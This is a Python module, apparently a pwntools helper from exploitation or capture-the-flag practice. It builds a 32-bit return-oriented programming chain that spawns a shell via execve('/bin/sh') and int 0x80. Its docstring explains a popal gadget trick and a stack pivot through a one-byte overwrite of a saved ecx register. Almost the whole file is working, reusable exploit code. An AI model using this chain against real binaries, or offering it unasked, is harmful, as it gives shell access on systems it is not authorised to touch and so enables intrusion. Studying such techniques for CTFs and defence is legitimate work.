"""32-bit execve("/bin/sh") through int 0x80 with a small ROP chain.

Static 32-bit binaries usually contain enough gadgets: set eax=11, ebx=ptr
to "/bin/sh", ecx=edx=0, then int 0x80. `popal` (pop all registers) is a
handy single gadget that loads all of them at once from the stack. Many
32-bit mains also restore esp from a saved ecx (lea esp,[ecx-4]), which lets
a one-byte overwrite of that saved ecx pivot the stack into your buffer.
"""
from pwn import ELF, ROP, context, flat

context.arch = "i386"


def chain(binary_path, binsh_addr=None, writable=None):
    elf = ELF(binary_path)
    rop = ROP(elf)
    if binsh_addr is None:
        binsh_addr = next(elf.search(b"/bin/sh\x00"), None)
    if binsh_addr is None:
        # write the string ourselves with read(0, writable, 8) first
        writable = writable or elf.bss(0x100)
        rop.call("read", [0, writable, 8])
        binsh_addr = writable
    popal = rop.find_gadget(["popal", "ret"])
    int80 = rop.find_gadget(["int 0x80"])
    if popal:
        # popal order: edi esi ebp esp(skipped) ebx edx ecx eax
        rop.raw(popal[0])
        rop.raw(flat(0, 0, 0, 0, binsh_addr, 0, 0, 11))
    else:
        rop(eax=11, ebx=binsh_addr, ecx=0, edx=0)
    rop.raw(int80[0])
    return rop
